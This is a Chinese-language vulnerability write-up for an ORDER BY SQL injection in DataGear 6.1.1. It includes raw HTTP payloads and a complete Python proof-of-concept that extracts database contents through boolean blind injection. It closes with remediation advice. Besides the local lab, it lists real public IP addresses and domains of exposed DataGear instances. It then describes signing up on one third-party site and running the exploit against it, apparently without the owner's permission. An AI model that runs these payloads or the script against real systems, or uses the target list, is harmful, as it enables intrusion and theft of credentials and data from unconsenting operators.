# DataGear 6.1.1 分页查询接口 ORDER BY SQL 注入漏洞复现

## 漏洞信息

| 项目 | 内容 |
|------|------|
| 漏洞名称 | DataGear 分页查询接口 ORDER BY SQL 注入漏洞 |
| 影响产品 | DataGear 数据可视化分析平台 |
| 影响版本 | DataGear 6.1.1（本地完整实测）、以及若干其他互联网资产的历史版本（5.2.0、3.2.0） |
| 漏洞类型 | SQL 注入（CWE-89） |
| 触发接口 | `POST /user/pagingQueryData`等四个接口（所有引用 `common.queryOrder` 的分页接口均受影响） |
| 利用条件 | 需要登录态；任意登录用户可访问。默认配置 `disableRegister=false` 允许自助注册 |
| 危害等级 | 高危 |
| 复现环境 | DataGear 6.1.1，默认端口 `50401`，内嵌 Derby 数据库 |

---

## 一、漏洞概述

DataGear 的分页查询接口通过 `@RequestBody PagingQuery` 接收前端传入的 JSON 排序参数，其中 `orders[].name` 未做任何白名单或格式校验，直接由 `MbSqlDialect.setQueryOrderParam()` 调用 `quote()` 拼接后写入 MyBatis 参数 `queryOrder`，最终在 `commonSqls.xml` 的 `ORDER BY ${queryOrder}` 处原样拼接到 SQL 语句中。

`MbSqlDialect.quote()` 只是简单地在标识符两侧加数据库引用符（Derby/PostgreSQL 等为 `"`，MySQL 为反引号 `` ` ``），**没有对内嵌的引用符做转义**。因此攻击者可以在 `orders[].name` 中闭合标识符，注入任意 SQL 表达式，实现报错差分与布尔盲注，读取 DataGear 元数据库中的用户表、密码哈希等数据。

---

## 二、影响范围

- DataGear 6.1.1版本以下
- 所有使用 `common.queryOrder` 分页排序片段的接口，例如：
  - `POST /user/pagingQueryData`
  - `POST /analysisProject/pagingQueryData`
  - `POST /dataSet/pagingQueryData`
  - `POST /chart/pagingQueryData`
  - 其他用户、角色、授权、看板等管理端分页接口

这里第一个接口都可以使用，但是后面三个接口需要系统在项目、数据集和图表哪里有数据才可以。

## 三、本地复现环境

### 3.1 环境信息

- DataGear 6.1.1
- 默认端口：`50401`
- 默认管理员账号：`admin / admin`
- 默认元数据库：内嵌 Derby（引用符为双引号 `"`）

### 3.2 启动与配置

1. 构建并启动 DataGear 6.1.1（本地调试可直接用 IDE 启动 `datagear-webapp` 模块）。
2. 为了便于脚本自动登录，可在 `config/application.properties` 中临时关闭登录验证

3. 浏览器访问：

```text
http://127.0.0.1:50401/
```

![image-20261217154855093](assets/image-20261217154855093.png)

由上图可知本地部署的是最新版本6.1.1

### 3.3 登录获取会话

使用admin/admin登陆过后，直接在浏览器登录后从开发者工具复制 `JSESSIONID`。

登录成功后响应会设置 Cookie：

```text
Set-Cookie: JSESSIONID=<登录后的会话ID>; Path=/; HttpOnly
```

后续复现请求均携带该 `JSESSIONID`。

---

## 四、漏洞复现步骤

### 步骤 1：基线请求（正常排序）

请求包：

```http
POST /user/pagingQueryData HTTP/1.1
Host: 127.0.0.1:50401
Accept: application/json
Accept-Language: zh-CN
Content-Type: application/json;charset=UTF-8
Cookie: JSESSIONID=<登录后的会话ID>
Content-Length: 64
Connection: close

{"page":1,"pageSize":10,"orders":[{"name":"name","type":"ASC"}]}
```

预期结果：HTTP `200`，返回用户分页 JSON 数据（包含 `items`、`total` 等字段）。

对应 curl：

```bash
curl -i -X POST "http://127.0.0.1:50401/user/pagingQueryData" \
  -H "Content-Type: application/json" \
  -b "JSESSIONID=<登录后的会话ID>" \
  -d '{"page":1,"pageSize":10,"orders":[{"name":"name","type":"ASC"}]}'
```

---

### 步骤 2：引号闭合，验证 SQL 语法错误

将 `orders[].name` 改为 `name"`，闭合 `quote()` 包裹的标识符，导致 SQL 语句出现未闭合引号。

请求包：

```http
POST /user/pagingQueryData HTTP/1.1
Host: 127.0.0.1:50401
Accept: application/json
Accept-Language: zh-CN
Content-Type: application/json;charset=UTF-8
Cookie: JSESSIONID=<登录后的会话ID>
Content-Length: 66
Connection: close

{"page":1,"pageSize":10,"orders":[{"name":"name\"","type":"ASC"}]}
```

预期结果：HTTP `500`，服务端抛出 SQL 语法错误（如 Derby 的 `SQLSyntaxErrorException`，提示未闭合的标识符/语法错误），说明 `name` 未经转义直接拼入了 SQL。

---

### 步骤 3：布尔/错误盲注差分（Derby）

闭合标识符后追加第二个 `ORDER BY` 表达式，使用 `CASE WHEN` 控制是否执行 `CAST("name" AS INT)`：

- 条件为真时，运行时执行 `CAST("name" AS INT)`，而 `name` 列的值为 `admin`，触发类型转换异常，返回 HTTP `400`（`DataIntegrityViolationException`）。
- 条件为假时，走 `ELSE 1`，不执行转换，正常返回 HTTP `200`。

#### 条件为真（1=1）

```http
POST /user/pagingQueryData HTTP/1.1
Host: 127.0.0.1:50401
Accept: application/json
Accept-Language: zh-CN
Content-Type: application/json;charset=UTF-8
Cookie: JSESSIONID=<登录后的会话ID>
Content-Length: 129
Connection: close

{"page":1,"pageSize":10,"orders":[{"name":"name\" ASC, CASE WHEN (1=1) THEN CAST(\"name\" AS INT) ELSE 1 END -- ","type":"ASC"}]}
```

预期结果：HTTP `400`，响应中包含 `DataIntegrityViolationException`（数据转换失败）。

![image-20261217155649378](assets/image-20261217155649378.png)

#### 条件为假（1=2）

```http
POST /user/pagingQueryData HTTP/1.1
Host: 127.0.0.1:50401
Accept: application/json
Accept-Language: zh-CN
Content-Type: application/json;charset=UTF-8
Cookie: JSESSIONID=<登录后的会话ID>
Content-Length: 129
Connection: close

{"page":1,"pageSize":10,"orders":[{"name":"name\" ASC, CASE WHEN (1=2) THEN CAST(\"name\" AS INT) ELSE 1 END -- ","type":"ASC"}]}
```

预期结果：HTTP `200`，正常返回用户列表。

![image-20261217155703559](assets/image-20261217155703559.png)



---

### 步骤 5：poc（布尔盲注提取数据库信息）

使用 `CASE WHEN (条件) THEN CAST("name" AS INT) ELSE 1 END` 作为布尔 oracle，通过二分法逐字符盲注提取数据库元数据。

本地 PoC 脚本：`D:\argus_work\repos\try.py`

运行示例：

```bash
python try.py --url http://127.0.0.1:50401 --session 9905AC026A7E498D259487047DE10B7A  --dbinfo     
```

实测输出示例：

![image-20261217160020214](assets/image-20261217160020214.png)

```text
[*] probe Derby: True
[+] DB_TYPE = Derby
[*] extracting version ...
[+] DB_VERSION = 6.1.1
```

`6.1.1` 来自 DataGear 元数据库的 `DATAGEAR_VERSION` 表：

```sql
SELECT MAX(VERSION_VALUE) FROM DATAGEAR_VERSION
```

此前同一注入点也可通过布尔盲注读取 `DATAGEAR_USER` 表，例如 `admin` 用户的 `USER_ID`、`USER_NAME`、`USER_PASSWORD`（密码哈希）。

```python


# DataGear queryOrder SQL 注入 PoC (Order.name -> ORDER BY ${queryOrder})
# 用法:
#   python poc_queryorder_sqli.py --url http://127.0.0.1:50401 --user admin --password admin
# 先登录、打基线、再做引号闭合报错差分和布尔德差分。

import argparse
import json
import sys

import requests


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:50401")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--session", default="153EAD4CEFBD625D1546805A23CACB73",
                    help="浏览器已登录的 JSESSIONID；传空字符串则走账号密码登录")
    ap.add_argument("--endpoint", default="/user/pagingQueryData")
    ap.add_argument("--quote", default='"',
                    help='DB 标识符引用符: Derby/PostgreSQL/Oracle/SQLServer 用 "，MySQL 用 `')
    ap.add_argument("--dbinfo", action="store_true", help="盲注识别数据库类型并提取版本号")
    ap.add_argument("--verify", action="store_true", help="校验 TLS 证书")
    args = ap.parse_args()

    s = requests.Session()
    base = args.url.rstrip("/")

    # 1) 会话：优先用 JSESSIONID，否则走登录
    if args.session:
        s.cookies.set("JSESSIONID", args.session)
        print("[*] using JSESSIONID:", args.session)
    else:
        r = s.post(base + "/login/doLogin",
                    data={"name": args.user, "password": args.password},
                    allow_redirects=False, timeout=10, verify=args.verify)
        print("[*] login:", r.status_code, "Location=", r.headers.get("Location"))
        if r.status_code not in (302, 303):
            print("[-] 登录失败:", r.status_code, r.text[:300])
            sys.exit(1)

    def query(order_name, page=1, page_size=10):
        body = {
            "page": page,
            "pageSize": page_size,
            "orders": [{"name": order_name, "type": "ASC"}]
        }
        # 打印真正发出的 payload，便于对照
        print("[>] orders.name =", json.dumps(order_name, ensure_ascii=False))
        return s.post(base + args.endpoint, json=body, timeout=15,
                    allow_redirects=False, verify=args.verify)

    # 2) 基线：正常列名，必须 200 且返回 JSON 列表（防止 session 过期被重定向到登录页）
    r = query("name")
    print("[*] baseline:", r.status_code, r.text[:200])
    ctype = r.headers.get("Content-Type", "").lower()
    if r.status_code != 200 or "json" not in ctype:
        print("[-] 基线不通：若为 302/登录页 HTML 说明 JSESSIONID 过期；"
            "否则检查接口路径/权限")
        sys.exit(1)

    q = args.quote

    # 3) 引号闭合 -> 标识符未闭合，SQL 语法错误（证明 name 原样拼进 SQL）
    #    生成 SQL: ORDER BY "name"" ASC
    bad = "name" + q
    r = query(bad)
    print("[*] quote-breakout:", r.status_code, r.text[:200])

    # 4) 布尔/错误差分：闭合引号后追加第二个排序键。
    #    Derby 会对常量表达式做编译期折叠（CAST('abc' AS INT) 无论条件真假都报错），
    #    所以改用列值 "name"（值 admin）做运行时转换：
    #    条件为真 -> 运行时 CAST("name" AS INT) 抛数据转换异常(400)
    #    条件为假 -> 走 ELSE 1，不执行转换，正常返回(200)
    if q == '"':
        cast_expr = f'CAST({q}name{q} AS INT)'      # Derby / SQL Server 风格
    else:
        cast_expr = f'CAST({q}name{q} AS SIGNED)'   # MySQL 风格

    # 生成 SQL (Derby):
    #   ORDER BY "name" ASC, CASE WHEN (1=1) THEN CAST("name" AS INT) ELSE 1 END -- " ASC
    p_true = f"name{q} ASC, CASE WHEN (1=1) THEN {cast_expr} ELSE 1 END -- "
    p_false = f"name{q} ASC, CASE WHEN (1=2) THEN {cast_expr} ELSE 1 END -- "

    rt = query(p_true)
    rf = query(p_false)
    print("[*] TRUE  payload:", rt.status_code, rt.text[:150])
    print("[*] FALSE payload:", rf.status_code, rf.text[:150])

    if rt.status_code != 200 and rf.status_code == 200:
        print("[+] 注入成立：TRUE=异常 / FALSE=200（条件可控 SQL 表达式执行）")
    else:
        print("[?] 未得到预期差分：检查 JSESSIONID 是否过期、DB 方言、引号字符是否正确")

    # 5) 数据库指纹（可选）：--dbinfo 时用布尔/错误差分识别数据库类型并提取版本
    if args.dbinfo:
        def sql_lit(text):
            return "'" + text.replace("'", "''") + "'"

        def oracle(cond_sql):
            """条件为真 -> 运行时 CAST("name" AS INT) 报 400；条件为假 -> 200。"""
            payload = (f"CASE WHEN ({cond_sql}) "
                       f"THEN CAST({q}name{q} AS INT) ELSE 1 END -- ")
            payload = f"name{q} ASC, {payload}"
            r = s.post(base + args.endpoint,
                       json={"page": 1, "pageSize": 10,
                             "orders": [{"name": payload, "type": "ASC"}]},
                       timeout=15, allow_redirects=False, verify=args.verify)
            if r.status_code == 400 and "DataIntegrityViolationException" in r.text:
                return True
            if r.status_code == 200:
                return False
            raise RuntimeError(f"oracle 异常: HTTP {r.status_code} {r.text[:200]}")

        def oracle_safe(cond_sql):
            """探测表达式不适用于当前库（表/函数不存在）时返回 None。"""
            try:
                return oracle(cond_sql)
            except RuntimeError:
                return None

        def extract_length(expr):
            lo, hi = 0, 512
            while lo < hi:
                mid = (lo + hi) // 2
                if oracle(f"LENGTH(({expr})) <= {mid}"):
                    hi = mid
                else:
                    lo = mid + 1
            return lo

        def extract_expr(expr):
            n = extract_length(expr)
            out = []
            for pos in range(1, n + 1):
                lo, hi = 32, 126
                while lo < hi:
                    mid = (lo + hi) // 2
                    cond = f"SUBSTR(({expr}), {pos}, 1) <= {sql_lit(chr(mid))}"
                    if oracle(cond):
                        hi = mid
                    else:
                        lo = mid + 1
                out.append(chr(lo))
                print(f"\r[*] {''.join(out)}", end="", flush=True)
            print()
            return "".join(out)

        # 各数据库的目录探测条件 + 版本查询表达式
        DB_PROBES = [
            ("Derby",      "(SELECT COUNT(*) FROM SYS.SYSTABLES) > 0",
                           "SELECT MAX(VERSION_VALUE) FROM DATAGEAR_VERSION"),
            ("MySQL",      "(SELECT COUNT(*) FROM information_schema.tables) > 0",
                           "SELECT @@version"),
            ("PostgreSQL", "(SELECT COUNT(*) FROM pg_catalog.pg_class) > 0",
                           "SELECT version()"),
            ("Oracle",     "(SELECT COUNT(*) FROM all_tables) > 0",
                           "SELECT banner FROM v$version WHERE ROWNUM = 1"),
            ("SQL Server", "(SELECT COUNT(*) FROM sys.tables) > 0",
                           "SELECT @@version"),
        ]

        print("[*] detecting database type ...")
        db_name, version_expr = None, None
        for name, probe, vexpr in DB_PROBES:
            res = oracle_safe(probe)
            print(f"[*] probe {name}: {res}")
            if res is True:
                db_name, version_expr = name, vexpr
                break

        if db_name is None:
            print("[-] 未能识别数据库类型")
            sys.exit(1)

        print(f"[+] DB_TYPE = {db_name}")
        print("[*] extracting version ...")
        try:
            version = extract_expr(version_expr)
            print(f"[+] DB_VERSION = {version}")
        except RuntimeError as e:
            print("[-]", e)
            sys.exit(1)


if __name__ == "__main__":
    main()
```

---

## 五、互联网公开资产测试

DataGear在互联网上资产较多，经过初步查找，我找到了347条匹配结果(158 条独立IP )

这里仅举例说明：

```
http://47.98.241.233:50401/
58.34.38.28:8087
123.179.0.130:10001
https://datagear.dreamplusgames.com
datagear.dreamplusgames.com
cdn.yunsw.cn
https://59.110.91.152
222.87.218.87:9999
120.26.109.171
47.103.6.105
47.98.241.233:50401
106.13.92.162:50100
https://report.carealliance.com.cn
https://221.236.31.25
101.42.30.151:8080
39.107.75.145
118.24.71.140:8111
```

这里我们已http://47.98.241.233:50401/为例。打开后因为这个漏洞需要登录获取JSESSIONID才可以利用，但是该网站站点存在注册功能，我们直接注册一个账号：try/123456

然后复制得到的 jsessionid
![image-20261217161236134](assets/image-20261217161236134.png)然后根据下面的命令来执行poc脚本文件即可：

```
python try.py --url http://47.98.241.233:50401/ --session C7503E0E3839A765523BE1E32AAEADCE  --dbinfo     
```

![image-20261217161446435](assets/image-20261217161446435.png)

## 六、危害说明

- 任意登录用户（包括默认配置下自助注册的普通用户）可在分页查询接口的 `orders[].name` 参数中注入任意 SQL 表达式。
- 通过布尔/报错盲注可读取 DataGear 元数据库中的用户表、角色表、权限配置、密码哈希等敏感数据。
- 若注入点所在数据库账号具备更高权限，还可进一步造成数据篡改、敏感文件读取或其他数据库层危害。
- 影响面覆盖所有复用 `common.queryOrder` 的分页接口，不仅限于 `/user/pagingQueryData`。

---

## 七、修复建议

1. **修复 `MbSqlDialect.quote()` 的转义逻辑**  
   对标识符内嵌的引用符进行双写转义，例如复用已有的 `JdbcUtil.quote()` 思路：

```java
public String quote(String identifier)
{
    if (identifier == null)
        return null;

    String iq = getIdentifierQuote();
    // 将标识符内部的引用符双写转义
    String escaped = identifier.replace(iq, iq + iq);
    return iq + escaped + iq;
}
```

2. **对 `Order.name` 做白名单校验**  
   在 `setQueryOrderParam()` 或 Controller 入口校验排序字段名，只允许合法列名格式：

```java
private static final Pattern ORDER_NAME_PATTERN =
        Pattern.compile("^[A-Za-z_][A-Za-z0-9_.]*$");
```

不满足格式的 `order.getName()` 直接拒绝（抛异常或忽略该排序字段）。

3. **更根本的防护**  
   排序字段无法像普通值一样使用 `#{}` 预编译，应在服务端建立接口允许排序的字段白名单映射（例如请求传字段标识，服务端映射为真实列名），不要直接把用户输入的字符串拼进 `ORDER BY`。

